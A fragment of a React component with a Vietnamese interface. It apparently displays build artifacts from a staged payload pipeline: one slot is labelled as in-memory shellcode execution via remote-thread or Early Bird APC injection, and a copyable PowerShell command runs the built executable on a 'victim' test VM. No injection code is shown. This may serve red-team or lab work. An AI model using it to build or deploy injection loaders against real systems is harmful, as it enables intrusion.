                          <span className="text-[10px] px-1.5 py-0.5 rounded bg-emerald-100 text-emerald-800 font-bold">
                            SLOT 4
                          </span>
                        </div>
                        <p className="text-[11px] text-zinc-500 mt-1">
                          Thực thi shellcode an toàn trong bộ nhớ (Remote Thread / APC Early Bird Injection).
                        </p>
                      </div>
                    </div>
                  </div>

                  {/* VM Execution & Testing Snippet */}
                  <div className="bg-white border border-zinc-200 rounded-lg p-5 shadow-xs">
                    <div className="flex items-center justify-between mb-2">
                      <h3 className="font-mono text-xs font-bold uppercase tracking-wider text-zinc-900 flex items-center gap-2">
                        <FileCheck size={14} className="text-zinc-600" />
                        <span>Lệnh kiểm thử trên máy ảo đích (Windows Victim VM)</span>
                      </h3>
                      <button
                        type="button"
                        onClick={() =>
                          handleCopyCommand(
                            `Start-Process -FilePath "C:\\AgentWorkspace\\bin\\${selectedArtifact.name}" -Wait`
                          )
                        }
                        className="inline-flex items-center gap-1 text-xs text-blue-600 hover:text-blue-800 font-medium cursor-pointer"
                      >
                        {copiedCmd ? <Check size={12} className="text-emerald-600" /> : <Copy size={12} />}
                        <span>{copiedCmd ? 'Đã sao chép' : 'Sao chép lệnh PowerShell'}</span>
                      </button>
                    </div>
                    <pre className="p-3 rounded bg-zinc-900 text-zinc-100 font-mono text-xs overflow-x-auto select-all">
                      <code>
                        # Chạy trực tiếp tệp thực thi trên máy ảo Windows 11 kiểm thử:{'\n'}
                        Start-Process -FilePath "C:\AgentWorkspace\bin\{selectedArtifact.name}" -Wait
                      </code>
                    </pre>
                  </div>
                </div>
              ) : (
                /* === SOURCE CODE & TEXT ARTIFACT VIEWER === */
                <div className="flex-1 flex flex-col min-h-0 bg-white overflow-hidden">
                  {/* Code Search Toolbar */}
                  <div className="px-4 py-2 border-b border-zinc-200 bg-white flex items-center justify-between gap-3 shrink-0">
                    <div className="relative flex-1 max-w-sm">
                      <Search size={12} className="absolute left-2.5 top-1/2 -translate-y-1/2 text-zinc-400" />
                      <input
                        type="text"
                        value={codeSearch}
                        onChange={(e) => setCodeSearch(e.target.value)}
                        placeholder="Tìm trong mã nguồn (vd: SLOT_, run_stage, CHECKPOINT)..."
                        className="w-full pl-7 pr-2.5 py-1 bg-zinc-50 border border-zinc-200 rounded text-xs text-zinc-900 placeholder:text-zinc-400 focus:outline-none focus:border-zinc-400 focus:bg-white font-mono"
                      />
                    </div>

                    <div className="flex items-center gap-1.5 text-[11px] font-mono text-zinc-500 shrink-0 select-none">
                      {codeSearch.trim() ? (
                        <span className="text-blue-700 font-medium">{matchingLineCount} dòng khớp</span>
                      ) : (
                        <div className="hidden sm:flex items-center gap-1">
                          {['SLOT', 'run_stage', 'CHECKPOINT', 'NTSTATUS'].map((token) => (
                            <button
                              key={token}
                              type="button"
                              onClick={() => setCodeSearch(token)}
                              className="px-1.5 py-0.5 rounded bg-zinc-100 hover:bg-zinc-200 text-zinc-600 text-[10px] cursor-pointer transition-colors"
                            >
                              {token}
                            </button>
                          ))}
                        </div>
                      )}
                    </div>
                  </div>

                  {/* Code Line Display */}
                  <div className="flex-1 overflow-auto bg-zinc-50/40 select-text">
                    {isLoadingContent ? (
                      <div className="h-60 flex flex-col items-center justify-center gap-2 text-xs text-zinc-500">
                        <Loader2 size={18} className="animate-spin text-blue-600" />
                        <span>Đang tải nội dung tệp...</span>
                      </div>
                    ) : contentError ? (
                      <div className="m-4 p-4 rounded-md bg-red-50 border border-red-200 text-xs text-red-700 font-mono flex items-start gap-2">
                        <AlertCircle size={15} className="shrink-0 mt-0.5" />
                        <div>
                          <span className="font-semibold block">Lỗi tải tệp:</span>
                          <span>{contentError}</span>
                        </div>
                      </div>
                    ) : (
                      <div className="py-2 font-mono text-[11.5px] leading-[1.6] text-zinc-800">
                        {previewLines.map((line, i) => {
                          const query = codeSearch.trim().toLowerCase();
                          const isSearchMatch = Boolean(query && line.toLowerCase().includes(query));
                          const isSlotMarker =
                            /\/\/\s*===\s*SLOT|run_stage_[1-4]|LOG_CHECKPOINT|record_checkpoint/i.test(line);

                          return (
                            <div
                              key={i}
                              className={clsx(
                                'flex px-3 hover:bg-zinc-100/80',
                                isSearchMatch
                                  ? 'bg-amber-100/70'
                                  : isSlotMarker
                                  ? 'bg-blue-50/70'
                                  : ''
                              )}
                            >
                              <span className="w-11 shrink-0 pr-3 text-right text-zinc-400 select-none tabular-nums text-[10.5px]">
                                {i + 1}
                              </span>
                              <span
                                className={clsx(
                                  'whitespace-pre overflow-x-visible',
                                  isSlotMarker && 'text-blue-900 font-semibold'
                                )}
                              >
                                {line || ' '}
                              </span>
                            </div>
                          );
                        })}
                      </div>
                    )}
                  </div>
                </div>
              )}
            </>
          ) : (
            /* Empty state fallback */
            <div className="flex-1 flex flex-col items-center justify-center p-8 text-center text-zinc-400">
              <HardDrive size={36} className="mb-3 text-zinc-300" />
              <h3 className="font-mono text-sm font-semibold text-zinc-700">Chưa chọn hiện vật</h3>
              <p className="text-xs text-zinc-400 max-w-sm mt-1">
                Chọn một tệp thực thi (.exe) hoặc mã nguồn C++ từ danh sách bên trái để kiểm tra chi tiết cấu trúc và nội dung.
              </p>
            </div>
          )}
        </div>
      </div>
    </div>
  );
}
